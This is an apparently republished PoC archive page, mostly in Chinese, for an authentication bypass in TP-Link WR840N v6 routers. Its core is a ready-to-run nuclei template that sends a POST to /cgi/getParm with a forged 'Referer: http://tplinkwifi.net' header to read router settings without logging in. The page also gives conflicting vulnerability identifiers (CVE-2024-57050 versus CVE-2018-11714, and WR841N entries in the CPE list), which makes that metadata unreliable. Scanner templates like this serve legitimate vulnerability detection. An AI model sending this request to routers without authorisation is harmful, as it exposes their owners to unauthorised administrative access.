---
title: 'tp-link-wr840n-auth-bypass: TP-LINK WR840N v6 up to 0.9.1 4.16 - Improper Authentication'
cve: ''
severity: 高危
type: ''
vendor: tp-link
product: tp-link-wr840n
published: '2026-08-18'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/tp-link-wr840n-auth-bypass.yaml
biupoc_url: https://poc.biu.life/ti/46C2b_qPuD3H8MMnww7bhwiTlJAzLME9pxLbNTUiDa7axdxInVlvDwG4iX55x2Tgpdb12U1mgUE577cqLl2BzwqBNHYWqq9Te9PN1yIiCn8s96MynepFcxYFcHdEkLTpQTeerRYcDQpc4F1HvQ
references:
- https://pentest-tools.com/vulnerabilities-exploits/tp-link-wr840n-v6-up-to-091-416-improper-authentication_26855
- https://github.com/Shuanunio/CVE_Requests/blob/main/TP-Link/WR840N%20v6/ACL%20bypass%20Vulnerability%20in%20TP-Link%20TL-WR840N.md
- https://advisories.checkpoint.com/defense/advisories/public/2025/cpai-2024-1624.html
- https://dbugs.ptsecurity.com/vulnerability/PT-2025-6737
- https://cn-sec.com/archives/3881586.html
- https://github.com/advisories/GHSA-c5g7-7w25-772m
- https://www.securiteinfo.com/cve/CVE-2024-57050.shtml
- https://vulmon.com/vulnerabilitydetails?qid=CVE-2024-57050
- https://nvd.nist.gov/vuln/detail/CVE-2024-57050
- https://www.cve.org/CVERecord?id=CVE-2024-57050
- https://cve.circl.lu/vuln/cve-2024-57050
- https://cvefeed.io/vuln/detail/CVE-2024-57050
- http://signatures.juniper.net/documentation/signatures/HTTP:MISC:TP-LINK-AUTH-BYPASS.html
- https://www.juniper.net/us/en/threatlabs/ips-signatures/detail.HTTP:MISC:TP-LINK-AUTH-BYPASS.html
- https://sploitus.com/exploit?id=PACKETSTORM:147964
- https://www.exploit-db.com/exploits/44781
- https://packetstormsecurity.com/files/147964
- https://fortiguard.fortinet.com/encyclopedia/ips/46311
---

# tp-link-wr840n-auth-bypass: TP-LINK WR840N v6 up to 0.9.1 4.16 - Improper Authentication

> 数据来源：[BiuPoC](https://poc.biu.life/ti/46C2b_qPuD3H8MMnww7bhwiTlJAzLME9pxLbNTUiDa7axdxInVlvDwG4iX55x2Tgpdb12U1mgUE577cqLl2BzwqBNHYWqq9Te9PN1yIiCn8s96MynepFcxYFcHdEkLTpQTeerRYcDQpc4F1HvQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：tp-link-wr840n
- **收录日期**：2026-08-18
- **PoC 状态**：Public

## 描述

A vulnerability in the TP-Link WR840N v6 router with firmware version 0.9.1 4.16 and earlier permits unauthorized individuals to bypass the authentication of some interfaces under the /cgi directory.When adding Referer- http-//tplinkwifi.net to the the request, it will be recognized as passing the authentication.

## PoC

```yaml
id: tp-link-wr840n-auth-bypass

info:
  name: TP-LINK WR840N v6 up to 0.9.1 4.16 - Improper Authentication
  author: DhiyaneshDK
  severity: critical
  description: |
    A vulnerability in the TP-Link WR840N v6 router with firmware version 0.9.1 4.16 and earlier permits unauthorized individuals to bypass the authentication of some interfaces under the /cgi directory.When adding Referer- http-//tplinkwifi.net to the the request, it will be recognized as passing the authentication.
  impact: |
    Unauthenticated attackers can bypass authentication by adding a specific Referer header, gaining unauthorized access to router administrative interfaces.
  remediation: |
    Update TP-Link WR840N v6 router to firmware version later than 0.9.1 4.16 that addresses the authentication bypass vulnerability.
  reference:
    - https://github.com/Shuanunio/CVE_Requests/blob/main/TP-Link/WR840N%20v6/ACL%20bypass%20Vulnerability%20in%20TP-Link%20TL-WR840N.md
    - https://www.exploit-db.com/exploits/44781/
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H
    cvss-score: 9.8
    cve-id: CVE-2018-11714
    cwe-id: CWE-287
    epss-score: 0.35365
    epss-percentile: 0.98312
    cpe: cpe:2.3:o:tp-link:tl-wr840n_firmware:0.9.1_3.16:*:*:*:*:*:*:*,cpe:2.3:h:tp-link:tl-wr840n:5.0:*:*:*:*:*:*:*,cpe:2.3:o:tp-link:tl-wr841n_firmware:0.9.1_4.16:*:*:*:*:*:*:*,cpe:2.3:h:tp-link:tl-wr841n:13.0:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    fofa-query: body="WR840N"
  tags: tp-link,auth-bypass,vuln

http:
  - raw:
      - |
        POST /cgi/getParm HTTP/1.1
        Host: {{Hostname}}
        Referer: http://tplinkwifi.net

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "$.ret=0;"
          - "var "
        condition: and

      - type: word
        part: content_type
        words:
          - "application/javascript"

      - type: status
        status:
          - 200
# digest: 4a0a0047304502201a1dc631c96a25a71a3d6edee466400fe696a5ebc116be335aa70f9ab5902853022100bc3a982525d021ef7d5592390ff641d2aa4cb5d47c8a225359880cbb8a21bf79:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_tp-link-wr840n-auth-bypass-tp-link-wr840n-v6-up-to-0-9-1-4-16-improper-authentication.yaml`](../../pocs/2026/2026_tp-link-wr840n-auth-bypass-tp-link-wr840n-v6-up-to-0-9-1-4-16-improper-authentication.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/tp-link-wr840n-auth-bypass.yaml
- https://pentest-tools.com/vulnerabilities-exploits/tp-link-wr840n-v6-up-to-091-416-improper-authentication_26855
- https://github.com/Shuanunio/CVE_Requests/blob/main/TP-Link/WR840N%20v6/ACL%20bypass%20Vulnerability%20in%20TP-Link%20TL-WR840N.md
- https://advisories.checkpoint.com/defense/advisories/public/2025/cpai-2024-1624.html
- https://dbugs.ptsecurity.com/vulnerability/PT-2025-6737
- https://cn-sec.com/archives/3881586.html
- https://github.com/advisories/GHSA-c5g7-7w25-772m
- https://www.securiteinfo.com/cve/CVE-2024-57050.shtml
- https://vulmon.com/vulnerabilitydetails?qid=CVE-2024-57050
- https://nvd.nist.gov/vuln/detail/CVE-2024-57050
- https://www.cve.org/CVERecord?id=CVE-2024-57050
- https://cve.circl.lu/vuln/cve-2024-57050
- https://cvefeed.io/vuln/detail/CVE-2024-57050
- http://signatures.juniper.net/documentation/signatures/HTTP:MISC:TP-LINK-AUTH-BYPASS.html
- https://www.juniper.net/us/en/threatlabs/ips-signatures/detail.HTTP:MISC:TP-LINK-AUTH-BYPASS.html
- https://sploitus.com/exploit?id=PACKETSTORM:147964
- https://www.exploit-db.com/exploits/44781
- https://packetstormsecurity.com/files/147964
- https://fortiguard.fortinet.com/encyclopedia/ips/46311
